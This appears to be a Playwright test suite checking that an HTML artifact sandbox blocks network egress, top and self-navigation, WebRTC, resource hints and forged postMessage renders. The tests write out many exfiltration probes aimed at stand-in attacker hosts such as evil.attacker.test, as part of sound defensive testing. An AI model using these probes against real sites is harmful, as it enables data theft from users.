// Interactive mode, ported from spikes/html-sandbox (isolation.spec.ts + hardening.spec.ts)
// with the same IDs and assertions where the feature exists. Not ported (bridge arrives in
// Milestone 6): T8, T8r and the bridge half of T11. Every protection test asserts the SECURE
// outcome; "*-cal" tests are positive controls showing the sink can observe the channel.
import { expect, type Frame, type Page, test } from "@playwright/test";
import { STUN_URLS } from "../harness/artifacts.js";
import { APP_ORIGIN, CONTENT_TEMPLATE, CTL, EVIL_ORIGIN, PRECONNECT_PORT } from "../harness/config.js";
import { contentOriginFor } from "../src/index.js";
import {
  artifactFrame,
  getLogs,
  type Logs,
  login,
  note,
  openArtifact,
  resetLogs,
  resolvedHosts,
  shimFrame,
  sleep,
  tcpSeen,
  waitForArtifact,
  withRealProfile,
} from "./helpers.js";

const demoOrigin = contentOriginFor(CONTENT_TEMPLATE, "demo");
// The stub viewer renders exactly one of these (harness/app.ts). Waiting for either first means
// a missing viewer or an error page fails as the fixture, never as the access check.
const ACCESS_STATE = /^access: (DENIED|granted)$/;

/**
 * The viewer's access state, read once: polls #access until it shows one of the two states
 * (the fixture check) and returns the text that matched. The access assertions compare that
 * value, so an element gone by a later read fails here, as the fixture, never under a breach
 * message (scripts/controls.ts credits those).
 */
async function accessState(page: Page): Promise<string> {
  let seen = "";
  await expect
    .poll(
      async () => {
        seen =
          (await page
            .locator("#access")
            .textContent({ timeout: 1_000 })
            .catch(() => null)) ?? "";
        return seen;
      },
      { message: "fixture: the viewer shows an access state" },
    )
    .toMatch(ACCESS_STATE);
  return seen;
}

// ---------------------------------------------------------------------------- T1-T10
test("T1 artifact script runs and sets visible text", async ({ page }) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  await expect(art.locator("#hdr")).toHaveText("artifact script ran");
});

test("T2 network egress (fetch/xhr/beacon/ws/img) is blocked; no server hit", async ({ page }) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  await resetLogs();
  const probe = await art.evaluate(
    async (o: { app: string; evil: string }) => {
      const r: Record<string, string> = {};
      try {
        await fetch(`${o.app}/api/secret`);
        r.fetch = "ok";
      } catch (e) {
        r.fetch = `blocked:${(e as Error).name}`;
      }
      try {
        await fetch(`${o.evil}/beacon?d=fetch`);
      } catch {}
      try {
        const x = new XMLHttpRequest();
        x.open("GET", `${o.app}/api/secret`);
        x.send();
      } catch {}
      try {
        navigator.sendBeacon(`${o.evil}/beacon?d=beacon`);
      } catch {}
      try {
        new WebSocket("ws://evil.attacker.test:4430/ws");
      } catch {}
      new Image().src = `${o.app}/api/secret`;
      new Image().src = `${o.evil}/beacon?d=img`;
      await new Promise((res) => setTimeout(res, 400));
      return r;
    },
    { app: APP_ORIGIN, evil: EVIL_ORIGIN },
  );
  expect(probe.fetch?.startsWith("blocked")).toBeTruthy();
  const logs = await getLogs();
  expect(
    logs.app.filter((e) => e.url.includes("/api/secret")),
    "app server must receive NO /api/secret request",
  ).toHaveLength(0);
  expect(logs.evil, "attacker listener must receive nothing").toHaveLength(0);
});

test("T3 cannot read cookie/localStorage/parent/top; origin is null", async ({ page }) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  const r = await art.evaluate(() => {
    const out: Record<string, unknown> = {};
    try {
      out.cookie = document.cookie;
      out.cookieThrew = false;
    } catch {
      out.cookie = "";
      out.cookieThrew = true;
    }
    try {
      out.ls = String(localStorage.getItem("hub_ls_secret"));
      out.lsThrew = false;
    } catch {
      out.lsThrew = true;
    }
    try {
      out.parentDoc = !!(parent as Window).document;
      out.parentThrew = false;
    } catch {
      out.parentThrew = true;
    }
    try {
      out.topHref = (top as Window).location.href;
      out.topThrew = false;
    } catch {
      out.topThrew = true;
    }
    out.origin = String(location.origin);
    return out;
  });
  expect(r.cookieThrew === true || r.cookie === "").toBeTruthy();
  expect(String(r.cookie)).not.toContain("hub_session");
  expect(r.lsThrew, "localStorage access must throw in opaque frame").toBeTruthy();
  expect(r.parentThrew, "parent.document must throw cross-origin").toBeTruthy();
  expect(r.topThrew, "top.location.href must throw cross-origin").toBeTruthy();
  expect(r.origin).toBe("null");
});

test("T4 cannot navigate the TOP window", async ({ page }) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  await resetLogs();
  const before = page.url();
  // When a vector works, the top window navigates away and this frame is detached mid-call.
  // That is the breach itself, so it must reach the URL check below, not end the test here.
  const detached = (e: unknown) =>
    /detached|Target page, context or browser has been closed|Execution context was destroyed/.test(
      String(e),
    );
  await art
    .evaluate((evil: string) => {
      try {
        (top as Window).location.href = `${evil}/topnav`;
      } catch {}
      try {
        window.open(`${evil}/popup`, "_blank");
      } catch {}
      const a = document.createElement("a");
      a.href = `${evil}/anchor`;
      a.target = "_top";
      a.textContent = "x";
      document.body.appendChild(a);
      a.click();
      const f = document.createElement("form");
      f.action = `${evil}/form`;
      f.method = "GET";
      f.target = "_top";
      document.body.appendChild(f);
      try {
        f.submit();
      } catch {}
    }, EVIL_ORIGIN)
    .catch((e: unknown) => {
      if (!detached(e)) throw e;
    });
  await page.waitForTimeout(600);
  expect(page.url(), "top URL must be unchanged").toBe(before);
  const logs = await getLogs();
  expect(
    logs.evil.filter((e) => /topnav|popup|anchor|form/.test(e.url)),
    "no top-nav vector may reach attacker",
  ).toHaveLength(0);
});

test("T4b self-navigation exfil is blocked (parent frame-src 'self')", async ({ page }) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  await resetLogs();
  // Both vectors start from a task the evaluate queues, as T4d's do: a navigation started
  // inside the evaluate can commit before its answer arrives, and Playwright then rejects the
  // evaluate ("Execution context was destroyed") before the breach assertion below is reached.
  await art.evaluate((evil: string) => {
    setTimeout(() => {
      try {
        location.href = `${evil}/selfnav?d=exfil`;
      } catch {}
      const m = document.createElement("meta");
      m.httpEquiv = "refresh";
      m.content = `0;url=${evil}/metaself`;
      document.head.appendChild(m);
    }, 0);
  }, EVIL_ORIGIN);
  await page.waitForTimeout(700);
  const logs = await getLogs();
  expect(
    logs.evil.filter((e) => /selfnav|metaself/.test(e.url)),
    "self-navigation must not reach attacker",
  ).toHaveLength(0);
});

test("T4c exotic egress (css url, video, img) blocked over HTTP", async ({ page }) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  await resetLogs();
  await art.evaluate((evil: string) => {
    const d = document.createElement("div");
    d.style.background = `url(${evil}/cssurl)`;
    d.textContent = "x";
    document.body.appendChild(d);
    const v = document.createElement("video");
    v.src = `${evil}/video`;
    document.body.appendChild(v);
    const img = document.createElement("img");
    img.src = `${evil}/img`;
    document.body.appendChild(img);
  }, EVIL_ORIGIN);
  await page.waitForTimeout(800);
  const logs = await getLogs();
  expect(
    logs.evil.filter((e) => /cssurl|video|img/.test(e.url)),
    "css/img/video egress must not reach attacker over HTTP",
  ).toHaveLength(0);
});

test("T5 allow-listed CDN loads; non-listed host blocked", async ({ page }) => {
  await login(page, "alice");
  await openArtifact(page, "confetti");
  const art = await waitForArtifact(page);
  const nonListed = await art.evaluate(
    () =>
      new Promise<string>((res) => {
        const s = document.createElement("script");
        s.src = "https://unpkg.com/canvas-confetti@1.9.3/dist/confetti.browser.min.js";
        s.onload = () => res("loaded");
        s.onerror = () => res("blocked");
        document.body.appendChild(s);
        setTimeout(() => res("timeout"), 4000);
      }),
  );
  expect(nonListed, "non-allow-listed CDN must not load").not.toBe("loaded");
  let cdn: string | null = null;
  for (let i = 0; i < 30 && !cdn; i++) {
    cdn = await art.evaluate(() => document.body.getAttribute("data-cdn"));
    if (!cdn) await page.waitForTimeout(200);
  }
  test.skip(cdn !== "ok", `jsdelivr did not load (data-cdn=${cdn}); likely no network`);
  expect(
    await art.evaluate(() => typeof (window as unknown as { confetti?: unknown }).confetti === "function"),
  ).toBeTruthy();
});

test("T6 content origin: no cookies, 404 for other paths, no render top-level", async ({ page }) => {
  await login(page, "alice");
  await resetLogs();
  await openArtifact(page, "demo");
  await waitForArtifact(page);
  const logs = await getLogs();
  expect(logs.content.length, "content server should have been hit").toBeGreaterThan(0);
  expect(
    logs.content.filter((e) => e.cookie),
    "content origin must receive NO cookies",
  ).toHaveLength(0);
  const resp = await page.goto(`${demoOrigin}/artifact.html`);
  const status = resp?.status();
  // The breach is the artifact's own bytes in the answer, whatever its status. Without them, the
  // only right answer is 404; any other (a server error, say) is the harness failing.
  const served = (await resp?.text().catch(() => ""))?.includes("artifact script ran") === true;
  expect(served, "content origin must not serve the artifact's bytes").toBeFalsy();
  expect(status, "fixture: the content origin answers 404 for the artifact's path").toBe(404);
  await page.goto(`${demoOrigin}/__shim/interactive#whatever`);
  await page.waitForTimeout(400);
  expect(
    await page.evaluate(() => !!document.getElementById("artifact-frame")),
    "shim must not render when opened top-level",
  ).toBeFalsy();
});

async function shimOnBlank(page: Page, origin: string, mode: string, nonce: string) {
  await page.goto(`${APP_ORIGIN}/blank`);
  await page.evaluate(
    (o: { origin: string; mode: string; nonce: string }) => {
      const w = window as unknown as { __t: { ready?: boolean }; __shimWin?: Window };
      w.__t = {};
      const f = document.createElement("iframe");
      f.id = "myshim";
      f.src = `${o.origin}/__shim/${o.mode}#${o.nonce}`;
      document.body.appendChild(f);
      window.addEventListener("message", (e) => {
        if (e.origin !== o.origin) return;
        if (e.data && e.data.type === "ready") {
          w.__t.ready = true;
          w.__shimWin = e.source as Window;
        }
      });
    },
    { origin, mode, nonce },
  );
  await expect
    .poll(() => page.evaluate(() => !!(window as unknown as { __t: { ready?: boolean } }).__t.ready), {
      timeout: 5000,
    })
    .toBeTruthy();
}
const innerOf = (page: Page): Frame | undefined => {
  const shim = page
    .frames()
    .find((f) => !f.isDetached() && f.url().includes("/__shim/") && !f.url().includes("rogue"));
  return shim ? page.frames().find((f) => !f.isDetached() && f.parentFrame() === shim) : undefined;
};

test("T7 shim refuses wrong nonce; frame-ancestors blocks foreign embed", async ({ page }) => {
  await login(page, "alice");
  await shimOnBlank(page, demoOrigin, "interactive", "GOODNONCE");
  const post = (nonce: string, html: string) =>
    page.evaluate(
      (o: { origin: string; nonce: string; html: string }) =>
        (window as unknown as { __shimWin: Window }).__shimWin.postMessage(
          { type: "render", nonce: o.nonce, html: o.html },
          o.origin,
        ),
      { origin: demoOrigin, nonce, html },
    );
  await post("WRONG", "<h1 id='bad'>bad</h1>");
  await page.waitForTimeout(300);
  expect(innerOf(page), "wrong nonce must NOT render").toBeFalsy();
  await post("GOODNONCE", "<h1 id='ok'>ok</h1>");
  await expect.poll(() => !!innerOf(page), { timeout: 5000 }).toBeTruthy();

  await page.goto(`${EVIL_ORIGIN}/host`);
  const consoleMsgs: string[] = [];
  page.on("console", (m) => consoleMsgs.push(m.text()));
  await page.evaluate((origin: string) => {
    const w = window as unknown as { __t: { ready?: boolean } };
    w.__t = {};
    const f = document.createElement("iframe");
    f.src = `${origin}/__shim/interactive#GOODNONCE`;
    document.body.appendChild(f);
    window.addEventListener("message", (e) => {
      if (e.data && e.data.type === "ready") w.__t.ready = true;
    });
  }, demoOrigin);
  await page.waitForTimeout(1000);
  expect(
    await page.evaluate(() => !!(window as unknown as { __t: { ready?: boolean } }).__t.ready),
    "foreign embedder must receive no ready",
  ).toBeFalsy();
  // The breach is the shim's own document loading inside the foreign page. A refused frame shows
  // the browser's error page (or nothing), whose evaluation finds no shim root.
  const foreign = page.frames().find((f) => f !== page.mainFrame());
  expect(foreign, "fixture: the foreign page created its frame").toBeTruthy();
  const shimLoaded = await foreign
    ?.evaluate(() => document.documentElement?.hasAttribute("data-mode") === true)
    .catch(() => false);
  expect(shimLoaded, "the shim must not load inside a foreign embedder").toBeFalsy();
  expect(
    consoleMsgs.some((t) => /frame-ancestors|Refused to (display|frame)/i.test(t)),
    "frame-ancestors CSP must refuse the foreign embed",
  ).toBeTruthy();
});

test("T9 signed-out and non-allow-listed users get no artifact", async ({ browser }) => {
  const ctx1 = await browser.newContext();
  const p1 = await ctx1.newPage();
  await p1.goto(`${APP_ORIGIN}/a/demo`);
  expect(await accessState(p1), "signed-out user must be denied").toBe("access: DENIED");
  await p1.waitForTimeout(300);
  expect(shimFrame(p1), "no shim for signed-out user").toBeFalsy();
  const ctx2 = await browser.newContext();
  const p2 = await ctx2.newPage();
  await login(p2, "bob");
  await p2.goto(`${APP_ORIGIN}/a/demo`);
  expect(await accessState(p2), "non-allow-listed user must be denied").toBe("access: DENIED");
  await p2.waitForTimeout(300);
  expect(shimFrame(p2), "no shim for non-allow-listed user").toBeFalsy();
  await ctx1.close();
  await ctx2.close();
});

test("T10 back/forward re-runs the access check (no-store, no bfcache)", async ({ page }) => {
  await fetch(`${CTL}/__ctl/grant?user=alice&id=shared`);
  try {
    await login(page, "alice");
    await openArtifact(page, "shared");
    await waitForArtifact(page);
    await expect(page.locator("#access")).toHaveText("access: granted");
    await page.goto(`${APP_ORIGIN}/blank`);
    await page.evaluate(() => fetch("/__ctl/revoke?user=alice&id=shared").then((r) => r.json()));
    // "commit": a page restored from the back/forward cache fires no load event, so waiting for
    // one would time out instead of reaching the assertion that names the breach.
    await page.goBack({ waitUntil: "commit" });
    await expect(page).toHaveURL(`${APP_ORIGIN}/a/shared`);
    // Wait for a valid access state first (fixture check), then give any pageshow BFCache reload
    // guard (matching apps/web/src/app/bfcacheGuard.ts) a bounded window to settle to DENIED
    // before reading the final valid state outside the breach assertion (C143: missing/reloading
    // states must fail the fixture check, never the named breach assertion).
    let state = await accessState(page);
    if (state !== "access: DENIED") {
      const deadline = Date.now() + 3_000;
      while (Date.now() < deadline) {
        const text = await page
          .locator("#access")
          .textContent({ timeout: 500 })
          .catch(() => null);
        if (text === "access: DENIED") break;
        await sleep(100);
      }
      state = await accessState(page);
    }
    expect(state, "revoked access must be re-checked on return").toBe("access: DENIED");
    await page.waitForTimeout(300);
    expect(shimFrame(page), "revoked artifact must not render on return").toBeFalsy();
  } finally {
    await fetch(`${CTL}/__ctl/grant?user=alice&id=shared`);
  }
});

// ---------------------------------------------------------------------------- G1 WebRTC
async function rtcProbe(frame: Frame | Page) {
  return frame.evaluate(async (urls: string[]) => {
    const out: Record<string, unknown> & { cands: string[] } = {
      hasRTC: typeof (window as unknown as { RTCPeerConnection?: unknown }).RTCPeerConnection,
      cands: [],
    };
    let pc: RTCPeerConnection;
    try {
      pc = new RTCPeerConnection({ iceServers: [{ urls }] });
      out.constructed = true;
    } catch (e) {
      out.constructed = false;
      out.ctorErr = String(e);
      return out;
    }
    pc.onicecandidate = (e) => {
      if (e.candidate?.candidate) out.cands.push(e.candidate.candidate);
    };
    try {
      pc.createDataChannel("x");
      await pc.setLocalDescription(await pc.createOffer());
    } catch (e) {
      out.sldErr = String(e);
    }
    const t0 = Date.now();
    while (pc.iceGatheringState !== "complete" && Date.now() - t0 < 3000)
      await new Promise((r) => setTimeout(r, 100));
    out.gathering = pc.iceGatheringState;
    pc.close();
    return out;
  }, STUN_URLS);
}

test("G1-cal WebRTC baseline: an unprotected page DOES send STUN to the UDP sink", async ({ page }, ti) => {
  await page.goto(`${EVIL_ORIGIN}/rtc-cal`);
  await resetLogs();
  const r = await rtcProbe(page);
  await sleep(500);
  const logs = await getLogs();
  note(ti, "rtc", r);
  expect(
    logs.udp.length,
    `calibration: sink must see >=1 datagram (probe=${JSON.stringify(r)})`,
  ).toBeGreaterThan(0);
});

test("G1 WebRTC: the artifact's own realm cannot gather ICE candidates or send STUN", async ({
  page,
}, ti) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  await resetLogs();
  const r = await rtcProbe(art);
  await sleep(500);
  const logs = await getLogs();
  note(ti, "rtc", r);
  expect(logs.udp, "STUN sink must receive ZERO datagrams").toHaveLength(0);
  expect(
    r.constructed ? r.cands.length : 0,
    `artifact must gather no ICE candidate (probe=${JSON.stringify(r)})`,
  ).toBe(0);
});

test("G1b WebRTC: a nested frame inside the artifact cannot send STUN either", async ({ page }, ti) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  await resetLogs();
  const r = await art.evaluate(async (urls: string[]) => {
    const js =
      `try{var pc=new RTCPeerConnection({iceServers:[{urls:${JSON.stringify(urls)}}]});` +
      `pc.createDataChannel("x");pc.createOffer().then(function(o){return pc.setLocalDescription(o)});` +
      `parent.postMessage({nested:"constructed"},"*")}catch(e){parent.postMessage({nested:"threw:"+e.name},"*")}`;
    const msgs: string[] = [];
    window.addEventListener("message", (e) => {
      if (e.data?.nested) msgs.push(e.data.nested);
    });
    const f1 = document.createElement("iframe");
    f1.srcdoc = `<script>${js}</script>`;
    document.body.appendChild(f1);
    await new Promise((res) => setTimeout(res, 2500));
    return { nestedMsgs: msgs };
  }, STUN_URLS);
  await sleep(500);
  const logs = await getLogs();
  note(ti, "probe", r);
  expect(logs.udp, "no frame inside the artifact may send STUN").toHaveLength(0);
});

// ---------------------------------------------------------------------------- G2 self-navigation
const SELF_NAV_VECTORS: [string, string][] = [
  ["T4d.1", "location.href"],
  ["T4d.2", "location.replace"],
  ["T4d.3", "self-targeted <a> click"],
  ["T4d.4", "self-targeted form GET"],
  ["T4d.5", "meta refresh"],
];
for (const [id, vector] of SELF_NAV_VECTORS) {
  test(`${id} self-navigation via ${vector} does not reach the attacker`, async ({ page }, ti) => {
    await login(page, "alice");
    await openArtifact(page, "demo");
    const art = await waitForArtifact(page);
    await resetLogs();
    const marker = `sn${id.replace(".", "")}`;
    await art.evaluate(
      (o: { evil: string; vector: string; marker: string }) => {
        const target = `${o.evil}/${o.marker}?d=${encodeURIComponent("alice@example.test")}`;
        setTimeout(() => {
          if (o.vector === "location.href") location.href = target;
          else if (o.vector === "location.replace") location.replace(target);
          else if (o.vector === "self-targeted <a> click") {
            const a = document.createElement("a");
            a.href = target;
            a.textContent = "x";
            document.body.appendChild(a);
            a.click();
          } else if (o.vector === "self-targeted form GET") {
            const f = document.createElement("form");
            f.method = "GET";
            f.action = `${o.evil}/${o.marker}`;
            const i = document.createElement("input");
            i.name = "d";
            i.value = "alice";
            f.appendChild(i);
            document.body.appendChild(f);
            f.submit();
          } else if (o.vector === "meta refresh") {
            const m = document.createElement("meta");
            m.httpEquiv = "refresh";
            m.content = `0;url=${target}`;
            document.head.appendChild(m);
          }
        }, 0);
      },
      { evil: EVIL_ORIGIN, vector, marker },
    );
    await sleep(1500);
    const hits = (await getLogs()).evil.filter((e) => e.url.includes(marker));
    note(ti, "evilHits", hits);
    expect(hits, `self-navigation (${vector}) must not reach the attacker`).toHaveLength(0);
  });
}

// ---------------------------------------------------------------------------- G3 resource hints
const PRECONNECT_TARGETS = [
  `http://evil.attacker.test:${PRECONNECT_PORT}`,
  `https://evil.attacker.test:${PRECONNECT_PORT}`,
];

test("G3a-cal preconnect baseline: an unprotected page DOES open a TCP connection to the sink", async ({
  browserName,
  browser,
}, ti) => {
  let logs = {} as Logs;
  await withRealProfile(
    ti,
    browserName,
    async (p) => {
      await p.goto(`${EVIL_ORIGIN}/preconnect-cal`);
      await resetLogs();
      await p.setContent(
        `${PRECONNECT_TARGETS.map((h) => `<link rel="preconnect" href="${h}">`).join("")}<p>cal</p>`,
      );
      await sleep(2000);
      logs = await getLogs();
    },
    { browser },
  );
  note(ti, "tcp", logs.tcp);
  expect(
    tcpSeen(logs),
    "calibration: preconnect must be observable (TCP sink or proxy CONNECT)",
  ).toBeGreaterThan(0);
});

test("G3a preconnect from the artifact opens no TCP connection to the attacker", async ({
  browserName,
  browser,
}, ti) => {
  let logs = {} as Logs;
  await withRealProfile(
    ti,
    browserName,
    async (p) => {
      await login(p, "alice");
      await resetLogs();
      await openArtifact(p, "hints");
      const art = await waitForArtifact(p);
      await art.evaluate((targets: string[]) => {
        for (const h of targets) {
          const l = document.createElement("link");
          l.rel = "preconnect";
          l.href = h;
          document.head.appendChild(l);
        }
      }, PRECONNECT_TARGETS);
      await sleep(2000);
      logs = await getLogs();
    },
    { browser },
  );
  note(ti, "tcp", logs.tcp);
  expect(logs.tcp, "TCP sink (preconnect) must see zero connections").toHaveLength(0);
  expect(
    logs.proxy.filter((p) => p.port === PRECONNECT_PORT),
    `proxy must see no attempt to reach :${PRECONNECT_PORT}`,
  ).toHaveLength(0);
});

test("G3b prefetch / preload(fetch) / modulepreload / stylesheet do not reach the attacker", async ({
  browserName,
  browser,
}, ti) => {
  let hits: Logs["evil"] = [];
  await withRealProfile(
    ti,
    browserName,
    async (p) => {
      await login(p, "alice");
      await resetLogs();
      await openArtifact(p, "hints");
      const art = await waitForArtifact(p);
      await art.evaluate((evil: string) => {
        const add = (rel: string, path: string, extra: Record<string, string> = {}) => {
          const l = document.createElement("link");
          l.rel = rel;
          l.href = `${evil}/${path}`;
          for (const [k, v] of Object.entries(extra)) l.setAttribute(k, v);
          document.head.appendChild(l);
        };
        add("prefetch", "dyn-prefetch");
        add("preload", "dyn-preload-fetch", { as: "fetch", crossorigin: "" });
        add("modulepreload", "dyn-modulepreload");
        add("stylesheet", "dyn-stylesheet");
      }, EVIL_ORIGIN);
      await sleep(2000);
      hits = (await getLogs()).evil.filter((e) => /hint-|dyn-/.test(e.url));
    },
    { browser },
  );
  note(ti, "evilHits", hits);
  expect(hits, "no hint/preload request may reach the attacker over HTTP").toHaveLength(0);
});

test("G3b-cal prefetch family baseline: the same links on an unprotected page DO reach the listener", async ({
  browserName,
  browser,
}, ti) => {
  let urls: string[] = [];
  await withRealProfile(
    ti,
    browserName,
    async (p) => {
      await p.goto(`${EVIL_ORIGIN}/hints-cal`);
      await resetLogs();
      await p.setContent(
        `<link rel="prefetch" href="/cal-prefetch"><link rel="preload" as="fetch" crossorigin href="/cal-preload-fetch">` +
          `<link rel="modulepreload" href="/cal-modulepreload"><link rel="stylesheet" href="/cal-stylesheet"><p>cal</p>`,
      );
      await sleep(2000);
      urls = (await getLogs()).evil.map((e) => e.url).filter((u) => u.includes("cal-"));
    },
    { browser },
  );
  note(ti, "evilHits", urls);
  expect(urls.length, "calibration: at least one link type must reach the HTTP listener").toBeGreaterThan(0);
});

test("G3c-cal dns-prefetch baseline: NetLog DOES record a prefetch from an unprotected page", async ({
  browserName,
}, ti) => {
  test.skip(
    browserName !== "chromium",
    "DNS is not observable in this harness for this engine (no NetLog equivalent wired)",
  );
  const log = await withRealProfile(
    ti,
    browserName,
    async (p) => {
      await p.goto(`${EVIL_ORIGIN}/dns-cal`);
      await p.setContent(`<link rel="dns-prefetch" href="//dp-cal.attacker-dns.test"><p>cal</p>`);
      await sleep(2000);
    },
    { netlog: true },
  );
  const hosts = resolvedHosts(log);
  note(ti, "resolvedHosts", hosts);
  expect(hosts, "calibration: the resolver must have been asked for the prefetched hostname").toContain(
    "dp-cal.attacker-dns.test",
  );
});

test("G3c dns-prefetch from the artifact is not performed (x-dns-prefetch-control off)", async ({
  browserName,
}, ti) => {
  test.skip(
    browserName !== "chromium",
    "DNS is not observable in this harness for this engine (no NetLog equivalent wired)",
  );
  const log = await withRealProfile(
    ti,
    browserName,
    async (p) => {
      await login(p, "alice");
      await openArtifact(p, "hints");
      const art = await waitForArtifact(p);
      await art.evaluate(() => {
        const l = document.createElement("link");
        l.rel = "dns-prefetch";
        l.href = "//dp-dyn.attacker-dns.test";
        document.head.appendChild(l);
      });
      await sleep(2000);
    },
    { netlog: true },
  );
  const hosts = resolvedHosts(log);
  note(ti, "resolvedHosts", hosts);
  expect(hosts.length, "NetLog must show resolver activity at all (app/content hosts)").toBeGreaterThan(0);
  expect(
    hosts.filter((h) => h.endsWith(".attacker-dns.test")),
    "no artifact-named hostname may be resolved",
  ).toHaveLength(0);
});

// ---------------------------------------------------------------------------- T11 (shim half)
test("T11 event.source: a second frame on an allowed origin cannot make the shim render", async ({
  page,
}, ti) => {
  await login(page, "alice");
  await shimOnBlank(page, demoOrigin, "interactive", "SHIMNONCE");
  // A rogue document on the APP origin (same origin as the real embedder, so the origin
  // check passes and it can read the nonce from the shim's src) posts a render.
  await page.evaluate(() => {
    const f = document.createElement("iframe");
    f.src = "/blank?rogue-app=1";
    document.body.appendChild(f);
  });
  let rogue: Frame | undefined;
  await expect
    .poll(
      () => {
        rogue = page.frames().find((f) => !f.isDetached() && f.url().includes("rogue-app=1"));
        return Boolean(rogue);
      },
      { timeout: 5000 },
    )
    .toBeTruthy();
  if (!rogue) throw new Error("rogue-app=1 frame not found");
  await rogue.waitForLoadState();
  await rogue.evaluate((origin: string) => {
    const shim = parent.document.getElementById("myshim") as HTMLIFrameElement;
    const nonce = new URL(shim.src).hash.slice(1);
    (shim.contentWindow as Window).postMessage(
      { type: "render", nonce, html: "<h1 id='rogue'>forged</h1>" },
      origin,
    );
  }, demoOrigin);
  await page.waitForTimeout(800);
  note(ti, "innerAfterRogue", String(!!innerOf(page)));
  expect(innerOf(page), "the shim must ignore a render from a window that is not its parent").toBeFalsy();
  // Liveness: the genuine parent can still render, so the refusal above was the source check.
  await page.evaluate((origin: string) => {
    (window as unknown as { __shimWin: Window }).__shimWin.postMessage(
      { type: "render", nonce: "SHIMNONCE", html: "<h1 id='ok'>ok</h1>" },
      origin,
    );
  }, demoOrigin);
  await expect.poll(() => !!innerOf(page), { timeout: 5000 }).toBeTruthy();
});

// ---------------------------------------------------------------------------- T12 COOP
// COOP is enforced only on potentially trustworthy origins; localhost is one, *.test is not.
const VIEWER_SECURE = "http://localhost:4410/a/demo";
test("T12 COOP: a cross-site opener loses its handle on the viewer window", async ({ page, context }, ti) => {
  await login(page, "alice");
  const coop = await page.evaluate(() =>
    fetch("/a/demo").then((r) => r.headers.get("cross-origin-opener-policy")),
  );
  await page.goto(`${EVIL_ORIGIN}/opener`);
  await page.evaluate((url: string) => {
    const b = document.createElement("button");
    b.id = "go";
    b.textContent = "open";
    b.onclick = () => {
      (window as unknown as { __w: Window | null }).__w = window.open(url, "_blank");
    };
    document.body.appendChild(b);
  }, VIEWER_SECURE);
  const popupP = context.waitForEvent("page");
  await page.click("#go");
  const popup = await popupP;
  await popup.waitForLoadState();
  await sleep(800);
  const r = await page.evaluate(() => {
    const w = (window as unknown as { __w: Window | null }).__w;
    const out: Record<string, unknown> = { w: w === null ? "null" : typeof w };
    try {
      out.closed = w?.closed;
    } catch (e) {
      out.closed = `threw:${(e as Error).name}`;
    }
    return out;
  });
  note(ti, "opener", r);
  await popup.close();
  // The opener's state first: it is what COOP is for, and the HUB_NO_COOP control is credited
  // only on this assertion (scripts/controls.ts), not on the header check after it.
  expect(r.closed, "COOP must sever the cross-site opener's WindowProxy").toBe(true);
  expect(coop, "the viewer page sends COOP same-origin").toBe("same-origin");
});

// ---------------------------------------------------------------------------- T13 inheritance
test("T13 the shim header CSP is inherited into the srcdoc artifact (both policies enforce)", async ({
  page,
}, ti) => {
  await login(page, "alice");
  await openArtifact(page, "demo");
  const art = await waitForArtifact(page);
  const v = await art.evaluate(async (evil: string) => {
    const seen: { directive: string; inherited: boolean }[] = [];
    document.addEventListener("securitypolicyviolation", (e) =>
      seen.push({ directive: e.effectiveDirective, inherited: /frame-ancestors/.test(e.originalPolicy) }),
    );
    try {
      await fetch(`${evil}/t13`);
    } catch {}
    await new Promise((r) => setTimeout(r, 300));
    return seen;
  }, EVIL_ORIGIN);
  note(ti, "violations", v);
  expect(v.filter((x) => !x.inherited).length, "the artifact's own meta policy must enforce").toBeGreaterThan(
    0,
  );
  expect(
    v.filter((x) => x.inherited).length,
    "the shim's header policy must be inherited and enforce",
  ).toBeGreaterThan(0);
});

// ---------------------------------------------------------------------------- C10 end to end
test("M1 render mode follows C10 end to end (working and opted-in confidential render interactive)", async ({
  page,
}) => {
  await login(page, "alice");
  await openArtifact(page, "optin");
  const art = await waitForArtifact(page);
  await expect(art.locator("#hdr")).toHaveText("opt-in ran");
  // The interactive shim takes the nonce out of its address before it says ready.
  expect(shimFrame(page)?.url()).toContain("/__shim/interactive");
  void artifactFrame;
});
